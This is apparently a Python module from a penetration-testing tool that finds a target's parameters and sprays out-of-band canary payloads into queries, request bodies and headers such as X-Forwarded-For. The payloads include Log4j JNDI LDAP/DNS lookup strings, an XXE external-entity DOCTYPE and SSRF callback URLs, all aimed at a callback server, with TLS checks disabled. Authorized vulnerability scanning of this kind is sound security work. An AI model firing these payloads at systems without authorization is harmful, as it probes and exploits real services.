"""
Proxsynth - Autonomous Out-of-Band (OAST) Canary Sprayer
Automatically discovers target parameters (query, form body, headers) and sprays
multi-protocol canary tokens (HTTP, DNS, LDAP/JNDI, XXE) across endpoints.
Correlates incoming out-of-band interactions to deterministically detect
Blind SSRF, Blind RCE, XXE, and Log4j with zero manual effort.
"""

import re
import json
import time
import asyncio
import urllib.parse
from typing import Dict, Any, List, Optional
import httpx

from backend.oast_engine import generate_oast_token, poll_oast_events, get_base_callback_url
from backend.user_agents import apply_rotating_user_agent
from backend.forward_proxy import _dispatch_log


CANARY_HEADER_CANDIDATES = [
    "X-Forwarded-For",
    "X-Real-IP",
    "Referer",
    "X-Api-Version",
    "X-Client-IP",
    "CF-Connecting-IP",
    "X-Wap-Profile",
    "Contact",
    "True-Client-IP",
    "X-Originating-IP",
    "X-Forwarded-Host"
]


def _build_canary_payloads(
    token: str,
    vuln_type: str,
    callback_url: str,
    dns_hostname: Optional[str] = None,
) -> List[str]:
    """Synthesizes targeted exploit vector payloads embedding the OAST callback token."""
    vuln_clean = vuln_type.lower().strip()
    payloads = []

    # Parse hostname for DNS / LDAP listeners
    parsed_cb = urllib.parse.urlparse(callback_url)
    cb_host = parsed_cb.hostname or "127.0.0.1"
    dns_host = (dns_hostname or "").strip() or f"{token}.oast.proxsynth.local"

    if vuln_clean in ["ssrf", "http", "all"]:
        payloads.append(f"{callback_url.rstrip('/')}/oast/{token}")
        payloads.append(f"http://{dns_host}/callback")

    if vuln_clean in ["dns", "all"]:
        payloads.append(dns_host)
        payloads.append(f"http://{dns_host}")

    if vuln_clean in ["jndi", "log4j", "all"]:
        # LDAP port 1390 and DNS port 5354 listeners
        payloads.append(f"${{jndi:ldap://{cb_host}:1390/{token}}}")
        payloads.append(f"${{jndi:dns://{cb_host}:5354/{token}}}")

    if vuln_clean in ["xxe", "all"]:
        payloads.append(f'<?xml version="1.0"?><!DOCTYPE root [<!ENTITY % xxe SYSTEM "http://{dns_host}/xxe"> %xxe;]><root>test</root>')

    return payloads or [f"{callback_url.rstrip('/')}/oast/{token}"]


async def spray_oast_canaries(
    target_url: str,
    method: str = "GET",
    headers: Optional[Dict[str, str]] = None,
    body: Optional[str] = "",
    target_params: Optional[List[str]] = None,
    vuln_types: Optional[List[str]] = None,
    project: str = "default",
    agent_id: str = "primary_agent",
    upstream_proxy: Optional[str] = None,
    spray_headers: bool = True,
    inject_hidden_headers: Optional[bool] = None,
    vuln_type: Optional[str] = None
) -> Dict[str, Any]:
    """
    Automates multi-parameter OAST canary spraying across target endpoints.
    """
    if inject_hidden_headers is not None:
        spray_headers = bool(inject_hidden_headers)
    if vuln_type and not vuln_types:
        vuln_types = [vuln_type] if isinstance(vuln_type, str) else list(vuln_type)

    proj = (project or "default").strip().lower()
    headers = dict(headers or {})
    apply_rotating_user_agent(headers)
    method = method.upper().strip()
    vuln_types = vuln_types or ["ssrf", "dns", "log4j"]
    base_cb_url = get_base_callback_url()

    # 1. Discover injectable parameters
    parsed_url = urllib.parse.urlparse(target_url)
    query_dict = urllib.parse.parse_qs(parsed_url.query, keep_blank_values=True)
    
    discovered_params: List[str] = list(query_dict.keys())
    
    # Check body parameters
    body_dict = {}
    body_form: Dict[str, List[str]] = {}
    if body and body.strip():
        try:
            body_dict = json.loads(body)
            if isinstance(body_dict, dict):
                discovered_params.extend(list(body_dict.keys()))
        except Exception:
            if "=" in body:
                body_form = urllib.parse.parse_qs(body, keep_blank_values=True)
                discovered_params.extend(list(body_form.keys()))

    if target_params:
        target_param_list = [p.strip() for p in target_params if p.strip()]
    else:
        target_param_list = list(set(discovered_params))
        # If no params found, add a canary query parameter and check high-impact headers
        if not target_param_list:
            target_param_list = ["test_canary"]

    canary_inventory: List[Dict[str, Any]] = []
    tokens_generated: List[str] = []

    proxy_kwargs = {}
    if upstream_proxy and upstream_proxy.strip():
        proxy_kwargs["proxy"] = upstream_proxy.strip()
    else:
        proxy_kwargs["proxy"] = None
        proxy_kwargs["trust_env"] = False

    limits = httpx.Limits(max_keepalive_connections=10, max_connections=20, keepalive_expiry=30.0)

    # 2. Generate canaries and dispatch requests concurrently
    async with httpx.AsyncClient(verify=False, follow_redirects=True, timeout=12.0, limits=limits, **proxy_kwargs) as client:
        for param in target_param_list:
            for v_type in vuln_types:
                # Generate unique OAST token for this exact (param, vuln_type) pair
                token_obj = generate_oast_token(
                    project=proj,
                    description=f"Canary for param '{param}' [{v_type.upper()}] on {target_url}",
                    vuln_type=v_type.upper()
                )
                token = token_obj["token"]
                tokens_generated.append(token)
                payloads = _build_canary_payloads(
                    token,
                    v_type,
                    base_cb_url,
                    dns_hostname=token_obj.get("dns_hostname"),
                )

                for p_load in payloads:
                    req_headers = dict(headers)
                    req_url = target_url
                    req_body = body

                    # Inject into query parameter
                    if param in query_dict or (method == "GET" and not body_dict and not body_form):
                        new_qs = dict(query_dict)
                        new_qs[param] = [p_load]
                        new_query_str = urllib.parse.urlencode(new_qs, doseq=True)
                        req_url = urllib.parse.urlunparse(parsed_url._replace(query=new_query_str))
                    
                    # Inject into JSON body if applicable
                    elif body_dict and isinstance(body_dict, dict) and param in body_dict:
                        new_body_dict = dict(body_dict)
                        new_body_dict[param] = p_load
                        req_body = json.dumps(new_body_dict)

                    # Inject into form-urlencoded body if applicable
                    elif body_form and param in body_form:
                        new_form = dict(body_form)
                        new_form[param] = [p_load]
                        req_body = urllib.parse.urlencode(new_form, doseq=True)

                    # Fallback: inject as query parameter if not a header candidate
                    elif param not in CANARY_HEADER_CANDIDATES:
                        new_qs = dict(query_dict)
                        new_qs[param] = [p_load]
                        new_query_str = urllib.parse.urlencode(new_qs, doseq=True)
                        req_url = urllib.parse.urlunparse(parsed_url._replace(query=new_query_str))
                    
                    # Inject into headers if candidate header
                    if param in CANARY_HEADER_CANDIDATES:
                        req_headers[param] = p_load

                    inventory_item = {
                        "param": param,
                        "token": token,
                        "vuln_type": v_type.upper(),
                        "payload": p_load,
                        "injected_url": req_url
                    }
                    canary_inventory.append(inventory_item)

                    # Dispatch canary request
                    try:
                        t0 = time.monotonic()
                        content_bytes = req_body.encode("utf-8") if req_body else None
                        resp = await client.request(
                            method=method,
                            url=req_url,
                            headers=req_headers,
                            content=content_bytes
                        )
                        dur_ms = int((time.monotonic() - t0) * 1000)

                        # Correlate outbound canary spray to HttpLog
                        try:
                            parsed_injected = urllib.parse.urlparse(req_url)
                            await _dispatch_log({
                                "project": proj,
                                "agent_id": agent_id,
                                "source": "OAST_SPRAYER",
                                "method": method,
                                "url": req_url,
                                "host": parsed_injected.netloc,
                                "path": parsed_injected.path or "/",
                                "status_code": resp.status_code,
                                "duration_ms": dur_ms,
                                "request_headers": req_headers,
                                "request_body": req_body or "",
                                "response_headers": dict(resp.headers),
                                "response_body": resp.text[:500] if resp.text else "",
                                "reasoning": f"[OAST Canary Spray] Token: {token} | Param: {param} | Type: {v_type.upper()}",
                                "flag_status": "POTENTIAL",
                                "finding_title": "",
                                "finding_severity": "INFO"
                            })
                        except Exception:
                            pass
                    except Exception:
                        pass

        # 2b. Spray high-impact hidden request headers if enabled
        if spray_headers:
            header_vuln_types = [v for v in vuln_types if v.lower() in ["ssrf", "log4j", "all"]] or ["ssrf"]
            for h_cand in CANARY_HEADER_CANDIDATES:
                for v_type in header_vuln_types:
                    token_obj = generate_oast_token(
                        project=proj,
                        description=f"Canary for header '{h_cand}' [{v_type.upper()}] on {target_url}",
                        vuln_type=v_type.upper()
                    )
                    token = token_obj["token"]
                    tokens_generated.append(token)
                    payloads = _build_canary_payloads(
                        token,
                        v_type,
                        base_cb_url,
                        dns_hostname=token_obj.get("dns_hostname"),
                    )

                    for p_load in payloads:
                        req_headers = dict(headers)
                        req_headers[h_cand] = p_load
                        req_url = target_url
                        req_body = body

                        inventory_item = {
                            "param": f"header:{h_cand}",
                            "token": token,
                            "vuln_type": v_type.upper(),
                            "payload": p_load,
                            "injected_url": req_url,
                            "injected_header": h_cand
                        }
                        canary_inventory.append(inventory_item)

                        try:
                            t0 = time.monotonic()
                            content_bytes = req_body.encode("utf-8") if req_body else None
                            resp = await client.request(
                                method=method,
                                url=req_url,
                                headers=req_headers,
                                content=content_bytes
                            )
                            dur_ms = int((time.monotonic() - t0) * 1000)
                            try:
                                parsed_injected = urllib.parse.urlparse(req_url)
                                await _dispatch_log({
                                    "project": proj,
                                    "agent_id": agent_id,
                                    "source": "OAST_SPRAYER",
                                    "method": method,
                                    "url": req_url,
                                    "host": parsed_injected.netloc,
                                    "path": parsed_injected.path or "/",
                                    "status_code": resp.status_code,
                                    "duration_ms": dur_ms,
                                    "request_headers": req_headers,
                                    "request_body": req_body or "",
                                    "response_headers": dict(resp.headers),
                                    "response_body": resp.text[:500] if resp.text else "",
                                    "reasoning": f"[OAST Hidden Header Spray] Token: {token} | Header: {h_cand} | Type: {v_type.upper()}",
                                    "flag_status": "POTENTIAL",
                                    "finding_title": "",
                                    "finding_severity": "INFO"
                                })
                            except Exception:
                                pass
                        except Exception:
                            pass

    # 3. Brief wait and poll for immediate hits
    await asyncio.sleep(0.5)
    confirmed_hits = []
    for tok in set(tokens_generated):
        events = await poll_oast_events(token=tok, project=proj, timeout_seconds=0.2)
        if events:
            for ev in events:
                confirmed_hits.append({
                    "token": tok,
                    "event": ev,
                    "matched_canary": next((c for c in canary_inventory if c["token"] == tok), None)
                })

    return {
        "status": "COMPLETED",
        "target_url": target_url,
        "method": method,
        "parameters_tested": target_param_list,
        "headers_tested": CANARY_HEADER_CANDIDATES if spray_headers else [],
        "vuln_types": [v.upper() for v in vuln_types],
        "total_canaries_sprayed": len(canary_inventory),
        "canary_inventory": canary_inventory,
        "immediate_hits_detected": confirmed_hits,
        "confirmed_vulnerabilities_count": len(confirmed_hits)
    }
